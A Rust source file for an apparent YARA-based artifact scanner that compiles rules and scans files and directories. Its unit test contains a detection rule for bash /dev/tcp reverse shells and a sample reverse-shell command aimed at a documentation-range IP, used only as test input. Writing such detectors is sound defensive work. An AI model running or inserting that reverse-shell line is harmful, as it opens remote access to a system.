//! Pure-Rust YARA rule compiler and artifact scanner powered by `boreal`.

use crate::error::SigCiError;
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

/// Compiled YARA scanner instance.
pub struct YaraEngine {
    scanner: boreal::Scanner,
    pub rule_count: usize,
}

impl YaraEngine {
    /// Compiles all `.yar` / `.yara` rule files from a file or directory.
    pub fn from_path(path: &Path) -> Result<Self, SigCiError> {
        if !path.exists() {
            return Err(SigCiError::Io {
                path: path.to_path_buf(),
                source: std::io::Error::new(
                    std::io::ErrorKind::NotFound,
                    "YARA rule path does not exist",
                ),
            });
        }

        let mut yara_files: Vec<PathBuf> = Vec::new();
        if path.is_file() {
            if is_yara_file(path) {
                yara_files.push(path.to_path_buf());
            }
        } else {
            for entry in WalkDir::new(path).into_iter().filter_map(Result::ok) {
                let entry_path = entry.path();
                if entry_path.is_file() && is_yara_file(entry_path) {
                    yara_files.push(entry_path.to_path_buf());
                }
            }
        }
        yara_files.sort();

        let mut compiler = boreal::Compiler::new();
        for file_path in &yara_files {
            let source_text =
                std::fs::read_to_string(file_path).map_err(|source| SigCiError::Io {
                    path: file_path.clone(),
                    source,
                })?;
            compiler
                .add_rules_str(&source_text)
                .map_err(|err| SigCiError::YaraCompile {
                    path: file_path.clone(),
                    reason: format!("{err:?}"),
                })?;
        }

        let scanner = compiler.finalize();
        let rule_count = scanner.rules().count();

        Ok(Self {
            scanner,
            rule_count,
        })
    }

    /// Compiles YARA rules directly from an in-memory source string.
    pub fn from_rules_str(source_text: &str) -> Result<Self, SigCiError> {
        let mut compiler = boreal::Compiler::new();
        compiler
            .add_rules_str(source_text)
            .map_err(|err| SigCiError::YaraCompile {
                path: PathBuf::from("<inline>"),
                reason: format!("{err:?}"),
            })?;
        let scanner = compiler.finalize();
        let rule_count = scanner.rules().count();
        Ok(Self {
            scanner,
            rule_count,
        })
    }

    /// Returns the names of all compiled YARA rules in this engine.
    pub fn rule_names(&self) -> Vec<String> {
        self.scanner.rules().map(|r| r.name.to_string()).collect()
    }

    /// Scans an in-memory byte slice and returns matched rule names.
    pub fn scan_bytes(&self, data: &[u8]) -> Result<Vec<String>, SigCiError> {
        let result =
            self.scanner
                .scan_mem(data)
                .map_err(|(err, _partial)| SigCiError::YaraCompile {
                    path: Path::new("<memory>").to_path_buf(),
                    reason: format!("{err:?}"),
                })?;

        Ok(result
            .rules
            .into_iter()
            .map(|r| r.name.to_string())
            .collect())
    }

    /// Reads and scans a file on disk, returning all matched YARA rule names.
    pub fn scan_file(&self, path: &Path) -> Result<Vec<String>, SigCiError> {
        let bytes = std::fs::read(path).map_err(|source| SigCiError::Io {
            path: path.to_path_buf(),
            source,
        })?;
        self.scan_bytes(&bytes)
    }

    /// Recursively scans all non-placeholder files in a directory (or a single file),
    /// returning a deterministic map of file path to matched YARA rule names.
    pub fn scan_directory(
        &self,
        path: &Path,
    ) -> Result<BTreeMap<PathBuf, Vec<String>>, SigCiError> {
        if !path.exists() {
            return Err(SigCiError::Io {
                path: path.to_path_buf(),
                source: std::io::Error::new(
                    std::io::ErrorKind::NotFound,
                    "artifact directory path does not exist",
                ),
            });
        }

        let mut files = Vec::new();
        if path.is_file() {
            if path.file_name().and_then(|n| n.to_str()) != Some(".gitkeep") {
                files.push(path.to_path_buf());
            }
        } else {
            for entry in WalkDir::new(path).into_iter().filter_map(Result::ok) {
                let entry_path = entry.path();
                if entry_path.is_file()
                    && entry_path.file_name().and_then(|n| n.to_str()) != Some(".gitkeep")
                {
                    files.push(entry_path.to_path_buf());
                }
            }
        }
        files.sort();

        let mut results = BTreeMap::new();
        for file_path in files {
            let matches = self.scan_file(&file_path)?;
            results.insert(file_path, matches);
        }
        Ok(results)
    }
}

fn is_yara_file(path: &Path) -> bool {
    matches!(
        path.extension().and_then(|e| e.to_str()),
        Some("yar" | "yara")
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_compile_and_scan_yara_rule() {
        let rule_src = r#"
rule Linux_Reverse_Shell_DevTcp {
    meta:
        description = "Detects bash /dev/tcp reverse shell artifact"
        author = "sig-ci"
    strings:
        $dev_tcp = "/dev/tcp/" ascii
        $redirect = ">&" ascii
    condition:
        $dev_tcp and $redirect
}
"#;
        let engine = YaraEngine::from_rules_str(rule_src).expect("should compile YARA rule");
        assert_eq!(engine.rule_count, 1);
        assert_eq!(engine.rule_names(), vec!["Linux_Reverse_Shell_DevTcp"]);

        let malicious = b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n";
        let matches = engine.scan_bytes(malicious).expect("scan should succeed");
        assert_eq!(matches, vec!["Linux_Reverse_Shell_DevTcp"]);

        let benign = b"#!/bin/bash\necho 'Hello world'\n";
        let benign_matches = engine.scan_bytes(benign).expect("scan should succeed");
        assert!(benign_matches.is_empty());
    }

    #[test]
    fn test_invalid_yara_syntax_returns_compile_error() {
        let bad_rule = "rule Broken { condition: nonexistent_identifier }";
        let res = YaraEngine::from_rules_str(bad_rule);
        assert!(matches!(res, Err(SigCiError::YaraCompile { .. })));
    }
}
